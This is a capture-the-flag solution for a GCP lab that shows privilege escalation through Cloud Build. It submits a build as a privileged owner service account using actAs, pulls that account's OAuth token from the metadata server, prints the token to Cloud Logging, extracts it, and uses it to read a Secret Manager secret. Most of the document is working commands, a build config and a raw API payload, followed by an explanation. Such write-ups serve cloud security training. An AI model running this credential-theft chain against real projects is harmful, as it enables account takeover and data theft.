# Solution: gcp-cloudbuild-001

## Summary

Submit a Cloud Build build pinned to run as the privileged `target_sa` using `iam.serviceAccounts.actAs` + `cloudbuild.builds.create`. The build step fetches `target_sa`'s OAuth token from the GCE metadata server and prints it to stdout, which lands in Cloud Logging. Read the token from the logs and use it directly against Google REST APIs.

---

## Step 1: Establish Identity

Confirm you are operating as `starting_sa`:

```bash
gcloud auth print-access-token --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com
# (verify via tokeninfo)
curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=TOKEN"
```

Confirm `starting_sa` holds no project-level role (cannot read the flag directly):

```bash
gcloud secrets versions access latest --secret=pl-gcp-cloudbuild-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

---

## Step 2: Identify the Privilege Escalation Path

Enumerate IAM policies on each service account in the project to find one where `starting_sa` holds `iam.serviceAccounts.actAs`:

```bash
# List SAs in the project
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com

# Check the IAM policy on the target SA
gcloud iam service-accounts get-iam-policy pl-prod-cb001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com
```

You will find that `starting_sa` holds a custom role that includes `iam.serviceAccounts.actAs` on `target_sa`. Check that `target_sa` holds `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID \
    --format=json | jq '.bindings[] | select(.role == "roles/owner")'
```

---

## Step 3: Craft the Exploit Build Config

Create a Cloud Build YAML config that fetches the metadata server token:

```yaml
# /tmp/cloudbuild-exfil.yaml
steps:
  - name: 'alpine'
    entrypoint: 'sh'
    args:
      - '-c'
      - |
        TOKEN=$(wget -qO- --header="Metadata-Flavor: Google" \
          "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token")
        EMAIL=$(wget -qO- --header="Metadata-Flavor: Google" \
          "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email")
        echo "EXFIL_EMAIL: $EMAIL"
        echo "EXFIL_TOKEN: $TOKEN"
options:
  logging: CLOUD_LOGGING_ONLY
```

**Key details**:
- `options.logging: CLOUD_LOGGING_ONLY` is **required** when specifying a custom `serviceAccount`. Omitting it causes the API to reject the submission.
- `alpine` with `wget` is used because it is a minimal image; `curl` would work equally well with any image that includes it.
- The `EXFIL_TOKEN` / `EXFIL_EMAIL` prefixes make log-grep trivial.

---

## Step 4: Submit the Build

```bash
gcloud builds submit --no-source \
    --config=/tmp/cloudbuild-exfil.yaml \
    --service-account="projects/PROJECT_ID/serviceAccounts/pl-prod-cb001-target@PROJECT_ID.iam.gserviceaccount.com" \
    --region=REGION \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com
```

Note the build ID from the output (or retrieve it from `gcloud builds list --region=REGION`).

**Raw API alternative** (technique minimum — no `resourcemanager.projects.get` needed):

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com)

curl -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "serviceAccount": "projects/PROJECT_ID/serviceAccounts/pl-prod-cb001-target@PROJECT_ID.iam.gserviceaccount.com",
    "steps": [{
      "name": "alpine",
      "entrypoint": "sh",
      "args": ["-c", "TOKEN=$(wget -qO- --header=\"Metadata-Flavor: Google\" \"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\"); echo \"EXFIL_TOKEN: $TOKEN\""]
    }],
    "options": {"logging": "CLOUD_LOGGING_ONLY"}
  }' \
  "https://cloudbuild.googleapis.com/v1/projects/PROJECT_ID/locations/REGION/builds"
```

---

## Step 5: Retrieve the Exfiltrated Token from Cloud Logging

Wait for the build to complete (typically ~60-90s), then read the exfiltrated token:

```bash
gcloud logging read \
    'resource.type="build" AND textPayload:"EXFIL_TOKEN"' \
    --project=PROJECT_ID \
    --limit=10 \
    --format='value(textPayload)' \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com
```

Extract the JSON access token from the `EXFIL_TOKEN:` line:

```bash
EXFILTRATED_TOKEN=$(gcloud logging read \
    "resource.type=\"build\" AND textPayload:\"EXFIL_TOKEN\"" \
    --project=PROJECT_ID \
    --limit=5 \
    --format='value(textPayload)' \
    --impersonate-service-account=pl-prod-cb001-start@PROJECT_ID.iam.gserviceaccount.com \
    | grep '^EXFIL_TOKEN: ' | head -1 | sed 's/^EXFIL_TOKEN: //' | jq -r '.access_token')
```

Verify it belongs to `target_sa`:

```bash
curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=$EXFILTRATED_TOKEN"
# email field should be: pl-prod-cb001-target@PROJECT_ID.iam.gserviceaccount.com
```

---

## Step 6: Read the CTF Flag

Use the exfiltrated bearer token directly against the Secret Manager REST API:

```bash
curl -s -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
    "https://secretmanager.googleapis.com/v1/projects/PROJECT_ID/secrets/pl-gcp-cloudbuild-001-flag/versions/latest:access" \
    | jq -r '.payload.data' | openssl base64 -d -A
```

This is the CTF flag for this scenario.

---

## Why This Works

1. **`iam.serviceAccounts.actAs` is the GCP analog of `iam:PassRole`**: When you specify `options.serviceAccount` in a Cloud Build submission, GCP checks whether the submitter has `iam.serviceAccounts.actAs` on the target SA before accepting the request. The actAs grant is SA-scoped — meaning it is an IAM binding *on the target SA's resource itself* (via `google_service_account_iam_member`), not a project-level binding — which is why it does not appear in `gcloud projects get-iam-policy`.

2. **Cloud Build workers have metadata server access**: Build steps run inside GCE-backed workers. The GCE metadata server exposes the service account's short-lived OAuth token to any process via `http://metadata.google.internal/...`. This is by design — it is how legitimate workloads authenticate — but it means anything running in the build can steal the token.

3. **`CLOUD_LOGGING_ONLY` required with custom SA**: When you specify a custom service account, Cloud Build cannot create a default Cloud Storage logging bucket using the build SA's credentials (the SA may not have Storage bucket creation rights). `options.logging: CLOUD_LOGGING_ONLY` tells Cloud Build to send build logs only to Cloud Logging, bypassing that requirement.

4. **Token is a raw bearer token, not gcloud impersonation**: The exfiltrated token is a standard OAuth2 access token. You use it directly in `Authorization: Bearer ...` headers against Google REST APIs. You do not need `iam.serviceAccounts.getAccessToken` on the target SA (which `starting_sa` does not have).
